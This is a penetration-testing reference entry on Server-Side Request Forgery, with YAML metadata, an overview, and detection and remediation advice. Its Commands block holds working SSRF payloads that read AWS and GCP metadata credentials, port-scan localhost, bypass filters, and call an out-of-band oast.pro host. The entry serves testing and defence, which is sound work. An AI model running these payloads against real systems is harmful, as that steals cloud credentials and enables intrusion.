---
id: WEB-SSRF
title: "Server-Side Request Forgery"
category: web-application
attack: ["T1190", "T1552.005"]
platforms: ["web", "cloud"]
tags: ["ssrf", "metadata", "cloud", "interactsh"]
tools: ["burpsuite", "ffuf", "curl"]
risk: medium
---
# Server-Side Request Forgery

> **ATT&CK:** T1190, T1552.005 · **Category:** Web Application (VAPT) · **Platforms:** web, cloud · **OPSEC risk:** medium

## Overview

SSRF abuses a server feature that fetches a user-supplied URL (webhooks, link previews, PDF/image fetchers, import-from-URL) to make the server issue requests to targets the attacker cannot reach directly. On engagements its highest impact is pivoting into internal services and, in cloud, reading the instance metadata service (IMDS) to steal IAM credentials. Blind SSRF is confirmed with an out-of-band interaction server.

## Commands

```bash
# Reach the AWS IMDS (v1) metadata root via the vulnerable fetcher.
curl -s "https://<TARGET>/fetch?url=http://169.254.169.254/latest/meta-data/"
# Enumerate the attached IAM role, then append the role name to read temporary keys.
curl -s "https://<TARGET>/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# GCP service-account token endpoint - only works if the app forwards the required Metadata-Flavor: Google header.
curl -s "https://<TARGET>/fetch?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
# Port-scan the server's localhost through SSRF using response size/status differences.
ffuf -u "https://<TARGET>/fetch?url=http://127.0.0.1:FUZZ/" -w ports.txt -mc all -fs 0
# Filter-bypass representations of 127.0.0.1 (decimal, IPv6, DNS) when localhost/169.254.x is blocklisted.
http://2130706433/  |  http://[::1]/  |  http://127.0.0.1.nip.io/
# Blind SSRF: point at an interactsh/Collaborator host and watch for the DNS/HTTP callback.
curl -s "https://<TARGET>/fetch?url=http://<SUBDOMAIN>.oast.pro/"
```

## Detection & OPSEC

SSRF makes the server originate traffic to internal/link-local addresses - visible in VPC flow logs, host egress logs, and internal IDS as a web-tier host suddenly talking to 169.254.169.254, 127.0.0.1:<internal-port>, or RFC1918 ranges. Access to IMDS and subsequent use of the stolen role are recorded in cloud audit trails (AWS CloudTrail shows API calls from an unusual source once credentials are used; GuardDuty has a dedicated InstanceCredentialExfiltration finding). Out-of-band confirmation generates attacker-controlled DNS lookups and HTTP hits that are themselves logged. Blind SSRF is low-content but the callback is a clear telltale.

## Remediation

Enforce IMDSv2 (session tokens + hop limit 1) and, where possible, disable IMDS entirely on instances that don't need it. Resolve and validate the destination against an allowlist of expected hosts, and reject link-local (169.254.0.0/16, fd00:ec2::254), loopback, and RFC1918 ranges after DNS resolution to defeat rebinding. Disable unused URL schemes (file:, gopher:, dict:) and follow-redirect behavior. Isolate the fetching service on a locked-down egress network segment, and alert on outbound connections to the metadata IP.

## References

- https://portswigger.net/web-security/ssrf
- https://owasp.org/www-community/attacks/Server_Side_Request_Forgery
- https://attack.mitre.org/techniques/T1552/005/

